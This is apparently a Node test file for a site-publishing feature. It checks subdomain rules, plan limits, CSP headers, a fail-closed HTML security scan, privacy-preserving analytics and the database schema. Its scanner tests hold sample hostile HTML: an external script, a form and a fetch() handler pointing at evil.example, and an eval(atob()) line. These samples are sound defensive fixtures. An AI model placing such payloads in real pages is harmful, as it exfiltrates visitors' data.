// Website Hosting & Publishing (V3 Task 2) — the properties this feature
// is not allowed to lose.
//
// Publishing changes what the app IS. Up to now every byte the AI produced
// was shown to its own author inside a sandboxed iframe. A published site
// is arbitrary generated HTML served from our origin to strangers, at an
// address we hand out, forever. Four things follow, and this file asserts
// each of them:
//
//   1. The ADDRESS is a namespace we control — reserved names cannot be
//      taken, and nothing that would shadow a real route or impersonate us
//      can be registered.
//   2. The HEADERS are the sandbox. A published page runs under a CSP that
//      allows what a single-file generated site needs and nothing else.
//   3. The SCAN is fail-closed at publish time, not advisory.
//   4. The ANALYTICS cannot hold personal data, by construction.
//
// Run: node scripts/tests/publishing.test.mjs
import { readFileSync } from "node:fs";
import { schemaSql, enablesRls } from "./lib/schema-sql.mjs";

let pass = 0,
  fail = 0;
function check(name, actual, expected) {
  const a = JSON.stringify(actual),
    e = JSON.stringify(expected);
  if (a === e) {
    pass++;
    console.log(`  PASS  ${name}`);
  } else {
    fail++;
    console.log(`  FAIL  ${name}\n        expected ${e}\n        actual   ${a}`);
  }
}
function checkTrue(name, cond, detail) {
  check(name, Boolean(cond), true);
  if (!cond && detail) console.log(`        ${detail}`);
}

const { loadTs } = await import("./load-ts.mjs");
const subdomain = await loadTs("src/lib/publishing/subdomain.ts");
const limits = await loadTs("src/lib/publishing/publish-limits.ts");
const scan = await loadTs("src/lib/website-html-security-scan.ts");
const publishing = await loadTs("src/lib/publishing/public-serving.ts");

const read = (f) => readFileSync(f, "utf8");

// ---------------------------------------------------------------------
console.log("== 1. the address is a namespace, not a free-for-all ==");
// ---------------------------------------------------------------------
for (const [value, why] of [
  ["acme", "a plain name"],
  ["acme-cafe", "a hyphenated name"],
  ["shop2024", "digits"],
  ["abc", "the minimum length"],
  ["a".repeat(30), "the maximum length"],
]) {
  checkTrue(`accepts "${value}" (${why})`, subdomain.validateSubdomain(value).ok);
}

for (const [value, reason, why] of [
  ["", "empty", "nothing"],
  ["ab", "too_short", "two characters"],
  ["a".repeat(31), "too_long", "31 characters"],
  ["Acme Cafe", "invalid_characters", "a space"],
  ["acme_cafe", "invalid_characters", "an underscore"],
  ["acme.cafe", "invalid_characters", "a dot"],
  ["acme/../etc", "invalid_characters", "path traversal"],
  ["-acme", "bad_edges", "a leading hyphen"],
  ["acme-", "bad_edges", "a trailing hyphen"],
  ["xn--acme", "bad_edges", "a punycode-looking double hyphen"],
]) {
  const result = subdomain.validateSubdomain(value);
  check(`refuses "${value}" (${why})`, result.ok ? "accepted" : result.reason, reason);
}

// Case and whitespace are normalised, never rejected — and what comes back
// is what gets STORED, so the row can only ever hold the canonical form.
check("uppercase is folded", subdomain.validateSubdomain("ACME").subdomain, "acme");
check("whitespace is trimmed", subdomain.validateSubdomain("  acme  ").subdomain, "acme");

// The reserved list. Each of these, in a customer's hands, is either a
// route collision or a phishing page at our own domain.
for (const reserved of [
  "www", "api", "admin", "login", "dashboard", "billing", "support",
  "security", "ionexa", "mail", "cdn", "verify", "payment", "noreply",
]) {
  const result = subdomain.validateSubdomain(reserved);
  check(`"${reserved}" is reserved`, result.ok ? "accepted" : result.reason, "reserved");
}
checkTrue("the reserved list is substantial", subdomain.RESERVED_SUBDOMAINS.size >= 60);

// Suggestions must never produce something the validator would then refuse
// — a pre-filled value the user has to fix is worse than an empty box.
for (const name of [
  "Acme Café",
  "Το Καφενείο μου",
  "  Bob's  Burgers!!  ",
  "A",
  "!!!",
  "",
  "A very long business name that definitely exceeds the limit for a subdomain",
]) {
  const suggestion = subdomain.suggestSubdomain(name);
  checkTrue(
    `a suggestion from "${name.slice(0, 30)}" is valid or empty ("${suggestion}")`,
    suggestion === "" || subdomain.validateSubdomain(suggestion).ok,
    suggestion
  );
}

// A Greek name suggests the address its owner would write (2027-01-01: it suggested nothing).
check("a Greek name in Latin letters", subdomain.suggestSubdomain("Φούρνος της Γειτονιάς"), "fournos-tis-geitonias");
check("its double letters as they sound", ["Ευάγγελος", "Μπάμπης & Υιοί", "Ψαροταβέρνα Ντόρα", "Αυγή"].map((n) => subdomain.suggestSubdomain(n)).join(" "), "evangelos bampis-yioi psarotaverna-ntora avgi");
check("Café keeps its e", subdomain.suggestSubdomain("Acme Café"), "acme-cafe");

// The URL shape, and the switch to real subdomains that must not require a
// data migration.
check(
  "path-based today",
  subdomain.publishedSiteUrl("acme", "https://ionexa.ai"),
  "https://ionexa.ai/s/acme"
);
check(
  "a trailing slash on the site URL does not double up",
  subdomain.publishedSiteUrl("acme", "https://ionexa.ai/"),
  "https://ionexa.ai/s/acme"
);
check(
  "a configured domain switches to a real subdomain, from the same stored row",
  subdomain.publishedSiteUrl("acme", "https://ionexa.ai", "ionexa.ai"),
  "https://acme.ionexa.ai"
);

// Rebuild's own address (Κομμάτι 4's third piece): a DIFFERENT prefix
// from publishedSiteUrl's, so the two namespaces never collide even for
// the same string.
check(
  "Rebuild apps live under /a/, never /s/",
  subdomain.publishedAppUrl("acme", "https://ionexa.ai"),
  "https://ionexa.ai/a/acme"
);
check(
  "a trailing slash on the app URL does not double up either",
  subdomain.publishedAppUrl("acme", "https://ionexa.ai/"),
  "https://ionexa.ai/a/acme"
);
checkTrue(
  "the same subdomain string under each prefix is two different addresses, not one",
  subdomain.publishedSiteUrl("acme", "https://ionexa.ai") !== subdomain.publishedAppUrl("acme", "https://ionexa.ai")
);

// ---------------------------------------------------------------------
console.log("\n== 2. fair use per plan ==");
// ---------------------------------------------------------------------
check("Free publishes nothing", limits.DEFAULT_PUBLISH_LIMITS.free, 0);
check("Starter: 1", limits.DEFAULT_PUBLISH_LIMITS.starter, 1);
// 3 -> 5 with the 2026-09-13 tiering: Growth is the plan that sells
// "five sites", and the published number has to be the refused one.
check("Growth: 5", limits.DEFAULT_PUBLISH_LIMITS.growth, 5);
check("Professional: 10", limits.DEFAULT_PUBLISH_LIMITS.professional, 10);
check("Ultimate: 30", limits.DEFAULT_PUBLISH_LIMITS.ultimate, 30);
checkTrue("Enterprise is unlimited", limits.DEFAULT_PUBLISH_LIMITS.enterprise === Infinity);

check("an env override applies", limits.parsePublishLimits({ PUBLISHED_SITE_LIMIT_GROWTH: "8" }).limits.growth, 8);
checkTrue(
  '"unlimited" is spellable, because Infinity is not typeable in a hosting dashboard',
  limits.parsePublishLimits({ PUBLISHED_SITE_LIMIT_STARTER: "unlimited" }).limits.starter === Infinity
);
for (const [value, why] of [
  ["lots", "not a number"],
  ["1.5", "not a whole number"],
  ["-1", "negative"],
  ["99999999", "absurd"],
]) {
  const result = limits.parsePublishLimits({ PUBLISHED_SITE_LIMIT_STARTER: value });
  check(`"${value}" is refused (${why})`, result.limits.starter, 1);
  checkTrue(`..."${value}" warns`, result.warnings.length === 1);
}
check("versions are capped", limits.MAX_SITE_VERSIONS, 20);
check("live edits per day are capped", limits.MAX_LIVE_EDITS_PER_SITE_PER_DAY, 20);

// ---------------------------------------------------------------------
console.log("\n== 3. the response headers ARE the sandbox ==");
// ---------------------------------------------------------------------
// Read as SOURCE for the directives that are literal text, and IMPORTED
// for frame-src, which is no longer literal — it is built from the scan's
// own allowlist, so the only honest way to check it is to ask the function
// what it emits. loadTs handles the `server-only` marker and node:crypto;
// the earlier note here said importing was impossible, which it is not.
const serving = read("src/lib/publishing/public-serving.ts");

for (const [directive, why] of [
  ["default-src 'self'", "nothing loads from a third party by default"],
  ["form-action 'self'", "a phishing page cannot POST a visitor's details to an attacker"],
  ["frame-ancestors 'none'", "the page cannot be framed for clickjacking"],
  ["base-uri 'none'", "a <base> tag cannot re-point every relative URL"],
  ["object-src 'none'", "no plugin surface"],
  ["upgrade-insecure-requests", "no mixed content"],
]) {
  checkTrue(`CSP: ${directive} — ${why}`, serving.includes(directive));
}
// The one that would undo all of the above.
checkTrue(
  "script-src does NOT allow an arbitrary external host",
  !/script-src[^"]*https:/.test(serving),
  "an https: source in script-src would let any injected <script src> execute"
);
checkTrue(
  "script-src is limited to self plus inline (single-file generated sites)",
  /script-src 'self' 'unsafe-inline'/.test(serving)
);
for (const header of [
  "X-Frame-Options",
  "X-Content-Type-Options",
  "Referrer-Policy",
  "Permissions-Policy",
]) {
  checkTrue(`${header} is set`, serving.includes(header));
}
checkTrue("the 404 is served under its own, tighter CSP", /default-src 'none'/.test(serving));
checkTrue("the 404 is not indexed", /noindex/.test(serving));

// The iframe hosts the CSP permits must be the same set the static scan
// permits — two allowlists that disagree means one of them is decoration.
//
// THIS CHECK USED TO BE THE DECORATION. It asked whether the word
// "youtube" appeared in both FILES, which two hand-written lists satisfy
// while saying different things — and they did: the scan allowed
// "youtube.com" with no subdomain, which this CSP's
// https://www.youtube.com blocks. A page passed the scan, got published,
// and failed to render its own video with no error anywhere.
//
// There is one list now (ALLOWED_IFRAME_EMBEDS, exported from the scan)
// and the directive is built from it, so this asserts the SETS are equal
// rather than that a word appears twice.
const cspFrameSrc = (serving.match(/frame-src[^"`;]*/) ?? [""])[0];
checkTrue(
  "frame-src is BUILT from the scan's allowlist, not repeated by hand",
  /frame-src \$\{ALLOWED_IFRAME_EMBEDS\.map\(/.test(serving)
);
checkTrue("...and nothing was hard-coded beside it", !/frame-src https:/.test(cspFrameSrc));
// And the same equality at RUNTIME, because a template that builds the
// wrong string is still one list disagreeing with itself.
const embeds = scan.ALLOWED_IFRAME_EMBEDS.map((e) => `https://${e.host}`);
const liveFrameSrc = String(
  (publishing.publishedSiteHeaders()["Content-Security-Policy"] ?? "")
)
  .split(";")
  .map((d) => d.trim())
  .find((d) => d.startsWith("frame-src")) ?? "";
check(
  "every allowed embed host appears in the served frame-src",
  embeds.filter((origin) => !liveFrameSrc.includes(origin)),
  []
);
check(
  "the served frame-src names no host the scan would flag",
  liveFrameSrc.replace("frame-src", "").trim().split(/\s+/).filter(Boolean).filter((o) => !embeds.includes(o)),
  []
);

// ---------------------------------------------------------------------
console.log("\n== 4. the scan is fail-closed at publish time ==");
// ---------------------------------------------------------------------
// At generation time a flagged site becomes a draft the user can
// regenerate. At publish time there is no "flag and continue" — the page
// would be live on our origin.
const publishRoute = read("src/app/api/websites/[id]/publish/route.ts");
checkTrue("publish strips external scripts", /stripDisallowedExternalScripts\(/.test(publishRoute));
checkTrue("publish scans what is left", /scanWebsiteHtmlForSecurityIssues\(/.test(publishRoute));
checkTrue(
  "...and REFUSES when anything is found",
  /issues\.length > 0[\s\S]{0,800}securityBlocked: true/.test(publishRoute)
);
checkTrue(
  "...before anything is written",
  publishRoute.indexOf("securityBlocked") < publishRoute.indexOf('.from("published_sites")\n        .insert')
    || publishRoute.indexOf("scanWebsiteHtmlForSecurityIssues(") < publishRoute.indexOf(".insert({")
);
checkTrue("the outcome is recorded either way", /logSecurityCheck\(/.test(publishRoute));

// The scanner itself, on the payloads that matter for a page served from
// our own origin.
for (const [html, why] of [
  ['<script src="https://evil.example/x.js"></script>', "an external script"],
  ['<form action="https://evil.example/collect">', "a form posting to a stranger"],
  ['<iframe src="https://evil.example/frame">', "an unknown iframe"],
  ['<div onclick="fetch(\'https://evil.example\')">', "a handler that phones home"],
  ["<script>eval(atob(x))</script>", "dynamically assembled code"],
]) {
  checkTrue(`the scan catches ${why}`, scan.scanWebsiteHtmlForSecurityIssues(html).length > 0);
}
// And does not fire on what a normal generated page contains.
check(
  "an ordinary generated page is clean",
  scan.scanWebsiteHtmlForSecurityIssues(
    `<!doctype html><html><head><style>body{color:#111}</style></head>
     <body><h1>Acme</h1><img src="https://images.unsplash.com/photo-1.jpg" alt="" />
     <button onclick="document.querySelector('.menu').classList.toggle('open')">Menu</button>
     <form action="/api/websites/abc/submit-form" method="post"><input name="email" /></form>
     <iframe src="https://www.youtube.com/embed/abc"></iframe></body></html>`
  ).length,
  0
);

// Rollback republishes, so it must scan too — "it passed last month" is
// not the claim being made when we serve it today.
const rollbackRoute = read("src/app/api/published/[id]/rollback/route.ts");
checkTrue("rollback scans before going live", /scanWebsiteHtmlForSecurityIssues\(/.test(rollbackRoute));
checkTrue("rollback refuses a version that fails", /securityBlocked: true/.test(rollbackRoute));
checkTrue(
  "rollback APPENDS a version rather than deleting history",
  /\.from\("site_versions"\)\s*\.insert\(/.test(rollbackRoute) &&
    !/\.from\("site_versions"\)[\s\S]{0,80}\.delete\(/.test(rollbackRoute)
);
checkTrue(
  "rollback requires the version to belong to THIS site",
  /\.eq\("published_site_id", publishedSiteId\)/.test(rollbackRoute)
);

// ---------------------------------------------------------------------
console.log("\n== 5. the public route ==");
// ---------------------------------------------------------------------
const publicRoute = read("src/app/s/[subdomain]/route.ts");
checkTrue("it never reads a session", !/auth\.getUser\(\)/.test(publicRoute));
checkTrue("it reads through the admin client", /createAdminClient\(\)/.test(publicRoute));
checkTrue(
  "it selects only what a visitor needs, never the whole row",
  /\.select\("id, user_id, html_content, status, is_active, updated_at"\)/.test(publicRoute)
);
checkTrue("it refuses anything that is not live", /status !== "live"/.test(publicRoute));
checkTrue("...or not active", /is_active !== true/.test(publicRoute));
checkTrue("it is rate limited before it touches the database",
  publicRoute.indexOf("publicRequestAllowed(request)") < publicRoute.indexOf("createAdminClient()"));
checkTrue("it validates the subdomain before querying",
  publicRoute.indexOf("validateSubdomain(") < publicRoute.indexOf("createAdminClient()"));
// A database error must NOT be reported as "this site does not exist" —
// that tells search engines to drop a live customer's page.
checkTrue("a database error is a 503, not a 404", /status: 503/.test(publicRoute));
checkTrue("...with Retry-After", /Retry-After/.test(publicRoute));
// The 404 must not distinguish "never existed" from "withdrawn", or it
// becomes a way to enumerate customers.
const notFoundBlock = publicRoute.slice(publicRoute.indexOf("const NOT_FOUND_HTML"));
checkTrue(
  "the 404 does not reveal whether the address was ever taken",
  !/unpublish|withdrawn|removed|expired/i.test(notFoundBlock)
);
// Awaited, NOT fire-and-forget: a serverless function is frozen when its
// response returns, so an unawaited write runs on a warm instance and
// silently never on a cold one. recordView swallows its own errors, so
// awaiting it still cannot fail the page.
// CHECKED BY SHAPE, NOT BY SPELLING. This was `/await recordView\(/`,
// which went red when the call moved inside a Promise.all — beside the
// owner-tier read the badge needs — even though the property it exists
// for was not only intact but clearer. What matters is that the write is
// awaited and that it happens BEFORE the response is returned; whether
// the await is on the call or on a Promise.all containing it is a
// formatting choice.
{
  // COMMENTS STRIPPED FIRST. Both routes explain this very rule — one of
  // them by QUOTING the wrong form, "`void recordView(...)` reads as the
  // cheaper option and is wrong here" — so a scan of the raw text finds
  // the mistake inside the sentence warning against it, and finds the
  // first `recordView(` in prose rather than in code.
  const strip = (text) => text.replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
  for (const [label, route] of [
    ["the site root", strip(publicRoute)],
    ["a site page", strip(readFileSync("src/app/s/[subdomain]/[page]/route.ts", "utf8"))],
  ]) {
    const at = route.indexOf("recordView(");
    checkTrue(`${label}: records the view`, at > 0);
    if (at <= 0) continue;
    // The 200 characters before the call: enough to reach an `await` on
    // the same statement, short enough not to reach an unrelated one.
    const before = route.slice(Math.max(0, at - 200), at);
    checkTrue(`${label}: the view write is awaited`, /await\s/.test(before));
    checkTrue(
      `${label}: and NOT fire-and-forget, which never runs on a cold instance`,
      !/void\s+recordView\(/.test(route)
    );
    // AGAINST THE SUCCESS RESPONSE, not the first one in the file. Both
    // routes return early for a rate limit and for a database error long
    // before they get near a view to record, so comparing with
    // indexOf("return new Response") compares with a refusal.
    checkTrue(
      `${label}: the page is returned AFTER the view is recorded`,
      route.indexOf("return new Response", at) > at
    );
  }
}
checkTrue(
  "...and cannot fail the response",
  /async function recordView[\s\S]{0,900}catch \(err\)[\s\S]{0,200}logApiError/.test(publicRoute)
);
// Compare against the code, not the comment that documents the old bug.
const publicRouteCode = publicRoute.replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
checkTrue("...and is not fire-and-forget", !/void recordView\(/.test(publicRouteCode));
// The Data Cache would otherwise serve a stale page and stop counting
// views — force-dynamic alone does not govern the fetches the route makes.
checkTrue("the route opts out of Next's fetch Data Cache", /fetchCache = "force-no-store"/.test(publicRouteCode));
checkTrue("...and out of route revalidation", /revalidate = 0/.test(publicRouteCode));
checkTrue("counting is one atomic RPC, not read-then-write", /rpc\("record_site_view"/.test(publicRoute));

// The middleware must not run an auth round trip on public traffic.
const middleware = read("src/proxy.ts");
checkTrue("published sites are excluded from the auth middleware", /\|s\/\|/.test(middleware));

// ---------------------------------------------------------------------
console.log("\n== 6. analytics that cannot hold personal data ==");
// ---------------------------------------------------------------------
// Was the loose `v3_website_hosting_migration.sql` at the repo root, which
// nothing ran. supabase/migrations is what builds the database.
const sql = schemaSql();
const analyticsBlock = sql.slice(
  sql.indexOf("create table if not exists public.site_analytics"),
  sql.indexOf("create unique index if not exists site_analytics_site_date_key")
);
for (const forbidden of ["ip", "user_agent", "referrer", "visitor_id", "cookie", "session", "path"]) {
  checkTrue(`site_analytics has no ${forbidden} column`, !new RegExp(`\\b${forbidden}\\b`, "i").test(analyticsBlock));
}
check(
  "it holds a date and two counters, nothing else",
  ["date", "views", "unique_visitors"].every((c) => analyticsBlock.includes(c)),
  true
);
checkTrue("no cookie is ever set on a public response", !/set-cookie|cookies\(\)/i.test(publicRoute + serving));
checkTrue(
  "the visitor fingerprint is salted, truncated and never stored",
  /createHash\("sha256"\)/.test(serving) && /\.slice\(0, 16\)/.test(serving) && !/insert.*fingerprint/i.test(serving)
);
// The limitation is stated rather than papered over.
checkTrue(
  "the per-instance limitation of unique counting is documented",
  /HONEST LIMITATION|not shared across serverless/i.test(serving)
);
// ...and the dashboard shows views, which are exact — not uniques.
const publishedPage = read("src/components/publishing/published-sites-list.tsx");
checkTrue("the dashboard shows views", /viewsThisWeek/.test(publishedPage));
checkTrue("...and does NOT present unique visitors as fact", !/unique_visitors/.test(publishedPage));

// ---------------------------------------------------------------------
console.log("\n== 7. the schema ==");
// ---------------------------------------------------------------------
checkTrue(
  "the subdomain is unique, case-insensitively",
  /create unique index[^;]*published_sites[^;]*lower\(subdomain\)/is.test(sql)
);
checkTrue(
  "one published site per website",
  /create unique index[^;]*published_sites_website_id_key[^;]*\(website_id\)/is.test(sql)
);
// Was a COUNT over a file that held only these three tables. Against the
// whole schema that number is 70 and says nothing about these three.
for (const table of ["published_sites", "site_versions", "site_analytics"]) {
  checkTrue(`${table} enables RLS`, enablesRls(sql, table));
}
checkTrue(
  "the view-counting RPC is executable only by the service role",
  /grant execute on function public\.record_site_view[^;]*to service_role/i.test(sql) &&
    /revoke all on function public\.record_site_view[^;]*from anon/i.test(sql)
);
checkTrue("the migration is idempotent", !/create table (?!if not exists)/.test(sql));
const backup = sql;
for (const table of ["published_sites", "site_versions", "site_analytics"]) {
  checkTrue(`${table} is in the full schema file`, backup.includes(`create table if not exists public.${table}`));
}

// ---------------------------------------------------------------------
console.log("\n== 8. publishing does not charge twice ==");
// ---------------------------------------------------------------------
// The HTML was generated once, paid for once, and reviewed once. Moving it
// to a URL is not a second AI action, and this asserts it never quietly
// becomes one.
checkTrue("publish makes no Anthropic call", !/messages\.(create|stream)/.test(publishRoute));
checkTrue("rollback makes no Anthropic call", !/messages\.(create|stream)/.test(rollbackRoute));
checkTrue("the public route makes no Anthropic call", !/messages\.(create|stream)/.test(publicRoute));
checkTrue("publish charges no credits", !/deductCredits|reserveCredits|settleReservation/.test(publishRoute));

// ---------------------------------------------------------------------
console.log("\n== 9. the existing Website Builder flow is not disturbed ==");
// ---------------------------------------------------------------------
// The brief for this feature is explicit that the builder must keep
// working. The integration is one import and one element, and the publish
// control owns all of its own state.
const workspace = read("src/components/website-builder/website-builder-workspace.tsx");
check("the workspace mounts the control exactly once", (workspace.match(/<PublishControl/g) ?? []).length, 1);
const control = read("src/components/publishing/publish-control.tsx");
checkTrue("the control fetches its own state", /fetch\(`\/api\/websites\/\$\{websiteId\}\/publish`\)/.test(control));
checkTrue(
  "a failed state read degrades to 'not published' rather than breaking the builder",
  /catch \{[\s\S]{0,200}A failed state read must not break the builder/.test(control)
);
checkTrue(
  "the control is disabled for a site that has not finished generating",
  /disabled=\{previewWebsite\.status !== "completed"\}/.test(workspace)
);

// ---------------------------------------------------------------------
console.log("\n== 7. the ceiling, and the answer to a clash ==");
// ---------------------------------------------------------------------
// TWO DEFECTS FOUND BY READING THE WHOLE ROUTE, 2026-09-18, and neither
// was visible to a gate that reads one clause.
// COMMENTS STRIPPED, for the same reason section 5 strips them: this
// route's own comments quote the shapes below — including the sentence
// about `!existing` being the gap — so a scan of the raw text would find
// the fix inside the note explaining it.
const stripSrc = (text) => text.replace(/\/\*[\s\S]*?\*\//g, "").replace(/^\s*\/\/.*$/gm, "");
const publishSource = stripSrc(read("src/app/api/websites/[id]/publish/route.ts"));

// THE CEILING WAS ASKED ONCE, ON FIRST PUBLISH. `if (!isAdmin &&
// !existing)` meant the plan check never ran again — and nothing in this
// tree unpublishes anything when a subscription ends, so an account that
// published on a paid plan and moved to Free kept its sites live AND kept
// pushing new content to them, through a route whose own refusal reads
// "Publishing is available on paid plans."
checkTrue(
  "the plan ceiling is asked on every publish, not only the first",
  /if\s*\(\s*!isAdmin\s*\)\s*\{/.test(publishSource),
  "the guard is conditional on `existing` again, so a downgraded account can publish for ever"
);
// STATED AS AN ABSENCE TOO, because the presence of one guard does not
// rule out the old one surviving on another path — and because this is
// the clause the comment stripper above is load-bearing for: the route's
// own note QUOTES `if (!isAdmin && !existing)` while explaining why it is
// gone, so an unstripped scan reads the explanation as the defect.
checkTrue(
  "no publish path still conditions the ceiling on the site already existing",
  !/!isAdmin\s*&&\s*!existing/.test(publishSource),
  "the old guard is back somewhere in this route"
);
checkTrue(
  "...and cap <= 0 refuses with upgradeRequired",
  /cap <= 0[\s\S]{0,200}upgradeRequired: true/.test(publishSource)
);
// AND THE COUNT EXCLUDES THE SITE BEING REPUBLISHED, or an account
// sitting exactly at its cap could never edit anything it already has.
checkTrue(
  "the live count excludes the site being republished",
  /if \(existing\) countQuery = countQuery\.neq\("id", existing\.id\)/.test(publishSource),
  "without this the ceiling refuses every edit at exactly the cap, which is a worse bug than the one it fixes"
);

// THE SAME CLASH, TWO ANSWERS. subdomainTaken() runs under the caller's
// own client, so RLS lets it see only the caller's rows — deliberately,
// because a check that saw every row would enumerate the platform's
// addresses. The unique index is the real arbiter. The INSERT path read
// it and answered 409 "taken"; the UPDATE path did not, so renaming a
// site to somebody else's address returned 500 and the dialog, which
// switches on `reason: "taken"`, lost the typed address and said the
// server broke.
const updateBlock = publishSource.slice(
  publishSource.indexOf("update_published") - 900,
  publishSource.indexOf("update_published") + 200
);
checkTrue(
  "a duplicate address on re-publish is a 409, not a 500",
  /duplicate key\|unique/.test(updateBlock) && /status: 409/.test(updateBlock),
  "the update path reports a unique-index violation as a server error"
);
checkTrue(
  "...and it carries reason 'taken', which is what the dialog switches on",
  /reason: "taken"[\s\S]{0,200}status: 409/.test(updateBlock)
);
// BOTH PATHS, BY SHAPE RATHER THAN BY COUNT. The first version of this
// asserted `reason: "taken"` appeared three times and the answer was
// four — a magic number guessed rather than derived, which is the shape
// docs/shapes.md calls a number printed and never judged, one line after
// judging one. What matters is that EACH error handler reads the unique
// index, so neither path can be the only one that answers properly.
const duplicateHandlers = (publishSource.match(/duplicate key\|unique/g) ?? []).length;
check("each write path reads the unique index for itself", duplicateHandlers, 2);

console.log(`\n${fail === 0 ? "ALL PASS" : "FAILURES"}: ${pass} passed, ${fail} failed`);
process.exit(fail === 0 ? 0 : 1);
